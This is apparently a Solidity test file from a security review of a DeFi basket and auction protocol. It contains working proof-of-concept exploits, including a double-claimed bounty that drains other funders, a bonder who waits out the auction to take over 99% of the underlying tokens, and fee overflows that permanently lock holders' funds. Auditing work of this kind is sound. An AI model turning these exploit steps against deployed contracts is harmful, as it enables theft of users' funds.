pragma solidity =0.8.7;
pragma experimental ABIEncoderV2;

import { Factory } from "../../contracts/Factory.sol";
import { Basket } from "../../contracts/Basket.sol";
import { Auction } from "../../contracts/Auction.sol";
import { TestToken } from "../../contracts/test/TestToken.sol";
import { IAuction } from "../../contracts/interfaces/IAuction.sol";
import { IBasket } from "../../contracts/interfaces/IBasket.sol";
import { IERC20 } from "@openzeppelin/contracts/token/ERC20/IERC20.sol";

interface VmC {
    function prank(address) external;
    function startPrank(address) external;
    function stopPrank() external;
    function roll(uint256) external;
    function warp(uint256) external;
}

contract Actor {}

contract ReviewCBase {
    VmC internal constant vm = VmC(address(uint160(uint256(keccak256("hevm cheat code")))));
    uint256 internal constant BASE = 1e18;

    Factory internal factory;
    Basket internal basket;
    Auction internal auction;
    TestToken internal tA;
    TestToken internal tB;
    TestToken internal tC;

    address internal publisher = address(0xB0B);
    address internal alice = address(0xA11CE);
    address internal bonder = address(0xB0DE);
    address internal carol = address(0xCA201);

    function _addrs2(address a, address b) internal pure returns (address[] memory r) {
        r = new address[](2); r[0] = a; r[1] = b;
    }
    function _u2(uint256 a, uint256 b) internal pure returns (uint256[] memory r) {
        r = new uint256[](2); r[0] = a; r[1] = b;
    }

    function _deploy(uint256 licenseFee) internal {
        vm.warp(1_000_000);
        vm.roll(100);
        Auction aImpl = new Auction();
        Basket bImpl = new Basket();
        factory = new Factory(IAuction(address(aImpl)), IBasket(address(bImpl)));
        tA = new TestToken("A", "A");
        tB = new TestToken("B", "B");
        tC = new TestToken("C", "C");

        vm.startPrank(publisher);
        uint256 id = factory.proposeBasketLicense(licenseFee, "Bk", "BK", _addrs2(address(tA), address(tB)), _u2(1e18, 1e18));
        tA.mint(1e18); tB.mint(1e18);
        tA.approve(address(factory), type(uint256).max);
        tB.approve(address(factory), type(uint256).max);
        basket = Basket(address(factory.createBasket(id)));
        vm.stopPrank();
        auction = Auction(address(basket.auction()));
    }

    function _mintFor(address who, uint256 amount) internal {
        vm.startPrank(who);
        tA.mint(amount * 2); tB.mint(amount * 2);
        tA.approve(address(basket), type(uint256).max);
        tB.approve(address(basket), type(uint256).max);
        basket.mint(amount);
        vm.stopPrank();
    }

    // queue + (after timelock) start an auction for the same token set
    function _startAuction() internal {
        vm.prank(publisher);
        basket.publishNewIndex(_addrs2(address(tA), address(tB)), _u2(1e18, 1e18));
        vm.roll(block.number + 5760);
        vm.prank(publisher);
        basket.publishNewIndex(_addrs2(address(tA), address(tB)), _u2(1e18, 1e18));
        require(auction.auctionOngoing(), "auction not started");
    }

    function _bond() internal {
        vm.startPrank(bonder);
        IERC20(address(basket)).approve(address(auction), type(uint256).max);
        auction.bondForRebalance();
        vm.stopPrank();
    }
}

contract ReviewCTest is ReviewCBase {
    address[] internal noAddr;
    uint256[] internal noU;

    /// C-01: withdrawBounty clears `active` only in memory, so one bounty is paid any number of times,
    /// draining every other bounty (and any basket-token bond) held by the Auction.
    function test_C01_bountyClaimedTwice() public {
        _deploy(1e15);
        _mintFor(alice, 100e18);
        _mintFor(bonder, 10e18);

        // two different funders each post 100 C as bounty
        vm.startPrank(alice); tC.mint(100e18); tC.approve(address(auction), 100e18);
        uint256 id0 = auction.addBounty(IERC20(address(tC)), 100e18); vm.stopPrank();
        vm.startPrank(carol); tC.mint(100e18); tC.approve(address(auction), 100e18);
        auction.addBounty(IERC20(address(tC)), 100e18); vm.stopPrank();

        _startAuction();
        vm.roll(block.number + 10500); // price has decayed below the current ratio
        _bond();

        uint256[] memory ids = new uint256[](2); ids[0] = id0; ids[1] = id0; // same bounty twice
        vm.prank(bonder);
        auction.settleAuction(ids, noAddr, noU, noAddr, noU);

        require(tC.balanceOf(bonder) == 200e18, "bonder got both bounties via id0 twice");
        require(tC.balanceOf(address(auction)) == 0, "carol's bounty drained");
    }

    /// C-02: the reverse Dutch auction has no floor. A bonder who waits until newRatio ~ 0 takes almost all
    /// underlying; holders cannot burn while the auction runs.
    function test_C02_waitingBonderDrainsBasket() public {
        _deploy(1e15);
        _mintFor(alice, 100e18);
        _mintFor(bonder, 1e18);

        _startAuction();
        // holders are locked in while the price decays
        vm.prank(alice);
        (bool ok,) = address(basket).call(abi.encodeWithSignature("burn(uint256)", 1e18));
        require(!ok, "burn should be blocked during auction");

        uint256 ib = basket.ibRatio();
        uint256 target = 1e15; // 0.1% of a normal ratio
        uint256 blocks = (2 * ib - target) * 10000 / BASE;
        vm.roll(block.number + blocks);
        _bond();

        uint256 supply = basket.totalSupply();
        uint256 newRatio = 2 * ib - blocks * BASE / 10000;
        uint256 keep = supply * 1e18 * newRatio / BASE / BASE + 1;
        uint256 balA = tA.balanceOf(address(basket));
        uint256 balB = tB.balanceOf(address(basket));
        vm.prank(bonder);
        auction.settleAuction(noU, noAddr, noU, _addrs2(address(tA), address(tB)), _u2(balA - keep, balB - keep));

        require(tA.balanceOf(bonder) > balA * 99 / 100, "bonder took >99% of A");

        uint256 aBefore = tA.balanceOf(alice);
        uint256 aliceShares = basket.balanceOf(alice);
        vm.prank(alice);
        basket.burn(aliceShares);
        uint256 got = tA.balanceOf(alice) - aBefore;
        require(got < aliceShares / 100, "alice gets back < 1% of her A");
    }

    /// C-03: once (block - auctionStart) * BASE / decrement > multiplier * ibRatio, settleAuction always
    /// underflows; bondForRebalance still takes bonds (always burned) and burn/mint stay blocked.
    function test_C03_auctionPastDecayCannotSettle() public {
        _deploy(1e15);
        _mintFor(alice, 100e18);
        _mintFor(bonder, 1e18);

        _startAuction();
        vm.roll(block.number + 20001);
        _bond(); // accepted
        vm.prank(bonder);
        (bool ok,) = address(auction).call(abi.encodeWithSelector(Auction.settleAuction.selector, noU, noAddr, noU, noAddr, noU));
        require(!ok, "settle can never succeed");
        vm.prank(alice);
        (ok,) = address(basket).call(abi.encodeWithSignature("burn(uint256)", 1e18));
        require(!ok, "holders locked");

        uint256 bondBal = IERC20(address(basket)).balanceOf(address(auction));
        require(bondBal > 0, "bond held");
        vm.roll(block.number + 5760);
        auction.bondBurn();
        require(IERC20(address(basket)).balanceOf(address(auction)) == 0, "bond burned");
    }

    /// C-04: changeLicenseFee does not settle fees at the old rate; the new rate is charged for the whole
    /// period since lastFee, including time before the change was even queued.
    function test_C04_licenseFeeAppliedRetroactively() public {
        _deploy(1e15); // 0.1%/yr
        _mintFor(alice, 100e18);

        vm.warp(block.timestamp + 300 days); // basket idle
        vm.prank(publisher);
        basket.changeLicenseFee(5e17); // queue 50%/yr
        vm.roll(block.number + 5760);
        vm.warp(block.timestamp + 1 days);
        vm.prank(publisher);
        basket.changeLicenseFee(5e17);

        uint256 ibBefore = basket.ibRatio();
        _mintFor(carol, 1e18); // any interaction triggers handleFees
        uint256 ibAfter = basket.ibRatio();
        // expected ~ 300d@0.1% + 1d@50% ~= 0.22% dilution; actual is 301d@50% ~= 41%
        require(ibAfter < ibBefore * 65 / 100, "holders diluted >35% by retroactive fee");
    }

    /// C-05: handleFees has no cap on feePct; once timeDiff*licenseFee >= ONE_YEAR*BASE, every mint, burn and
    /// bondBurn reverts forever (elapsed time only grows), locking all underlying.
    function test_C05_feePctOverflowBricksBasket() public {
        _deploy(1e15);
        _mintFor(alice, 100e18);
        // publisher raises fee through the normal timelock (no upper bound)
        vm.prank(publisher);
        basket.changeLicenseFee(1e22);
        vm.roll(block.number + 5760);
        vm.prank(publisher);
        basket.changeLicenseFee(1e22); // also settles nothing; lastFee unchanged since mint
        vm.warp(block.timestamp + 1 days);

        vm.prank(alice);
        (bool ok,) = address(basket).call(abi.encodeWithSignature("burn(uint256)", 1e18));
        require(!ok, "burn bricked");
        vm.warp(block.timestamp + 3650 days);
        vm.prank(alice);
        (ok,) = address(basket).call(abi.encodeWithSignature("burn(uint256)", 1e18));
        require(!ok, "still bricked forever");
        require(tA.balanceOf(address(basket)) >= 100e18, "funds stuck");
    }

    /// C-05b: same brick with a fee fixed at creation and no publisher action: 100%/yr basket idle 1 year.
    function test_C05b_idleBasketBricks() public {
        _deploy(1e18);
        _mintFor(alice, 100e18);
        vm.warp(block.timestamp + 365.25 days);
        vm.prank(alice);
        (bool ok,) = address(basket).call(abi.encodeWithSignature("burn(uint256)", 1e18));
        require(!ok, "burn bricked");
    }

    /// C-06: when totalSupply reaches 0, handleFees divides 0/0 and the basket can never be minted again.
    function test_C06_zeroSupplyBricksBasket() public {
        _deploy(1e15);
        uint256 bal = basket.balanceOf(publisher);
        vm.prank(publisher);
        basket.burn(bal);
        require(basket.totalSupply() == 0, "supply zero");
        vm.warp(block.timestamp + 1 days);
        vm.startPrank(alice);
        tA.mint(10e18); tB.mint(10e18);
        tA.approve(address(basket), type(uint256).max);
        tB.approve(address(basket), type(uint256).max);
        (bool ok,) = address(basket).call(abi.encodeWithSignature("mint(uint256)", 1e18));
        vm.stopPrank();
        require(!ok, "mint bricked forever");
    }

    /// C-07: a queued publisher change can never be cancelled or replaced.
    function test_C07_pendingPublisherNotCancellable() public {
        _deploy(1e15);
        vm.prank(publisher);
        basket.changePublisher(address(0xDEAD1)); // wrong address queued
        vm.roll(block.number + 100000);
        vm.prank(publisher);
        (bool ok,) = address(basket).call(abi.encodeWithSignature("changePublisher(address)", address(0xBEEF)));
        require(!ok, "can never move to any other address");
    }

    /// C-08: a queued license-fee change below a later-raised factory minLicenseFee can never finalize nor be
    /// replaced: the basket fee is frozen forever.
    function test_C08_pendingFeeFrozenByMinRaise() public {
        _deploy(1e15);
        vm.prank(publisher);
        basket.changeLicenseFee(2e15);
        factory.setMinLicenseFee(3e15); // routine owner config change while the fee change is in flight
        vm.roll(block.number + 5760);
        vm.prank(publisher);
        (bool ok,) = address(basket).call(abi.encodeWithSignature("changeLicenseFee(uint256)", 2e15));
        require(!ok, "cannot finalize");
        vm.prank(publisher);
        (ok,) = address(basket).call(abi.encodeWithSignature("changeLicenseFee(uint256)", 5e15));
        require(!ok, "cannot replace");
        require(basket.licenseFee() == 1e15, "fee frozen");
    }

    // ---- seen-low attempts ----

    /// second publishNewIndex call starts the auction with the FIRST queued weights; its own args are ignored
    function test_S_secondPublishArgsIgnored() public {
        _deploy(1e15);
        vm.prank(publisher);
        basket.publishNewIndex(_addrs2(address(tA), address(tB)), _u2(1e18, 1e18));
        vm.roll(block.number + 5760);
        vm.prank(publisher);
        basket.publishNewIndex(_addrs2(address(tA), address(tC)), _u2(5e17, 5e17));
        (address[] memory p,) = basket.getPendingWeights();
        require(p[1] == address(tB), "args of the starting call ignored");
    }

    /// pullUnderlying rounds down: minting with a tiny weight token can pull 0 of it
    function test_S_mintRoundingFree() public {
        vm.warp(1_000_000);
        Auction aImpl = new Auction();
        Basket bImpl = new Basket();
        factory = new Factory(IAuction(address(aImpl)), IBasket(address(bImpl)));
        tA = new TestToken("A", "A");
        vm.startPrank(publisher);
        address[] memory t = new address[](1); t[0] = address(tA);
        uint256[] memory w = new uint256[](1); w[0] = 1e6; // e.g. a 6-decimal token, 1 unit per share
        uint256 id = factory.proposeBasketLicense(1e15, "Bk", "BK", t, w);
        tA.mint(1e18); tA.approve(address(factory), type(uint256).max);
        basket = Basket(address(factory.createBasket(id)));
        vm.stopPrank();
        vm.startPrank(alice);
        uint256 before = tA.balanceOf(alice);
        basket.mint(1e11);
        vm.stopPrank();
        require(tA.balanceOf(alice) == before && basket.balanceOf(alice) == 1e11, "shares minted for 0 tokens");
    }
}
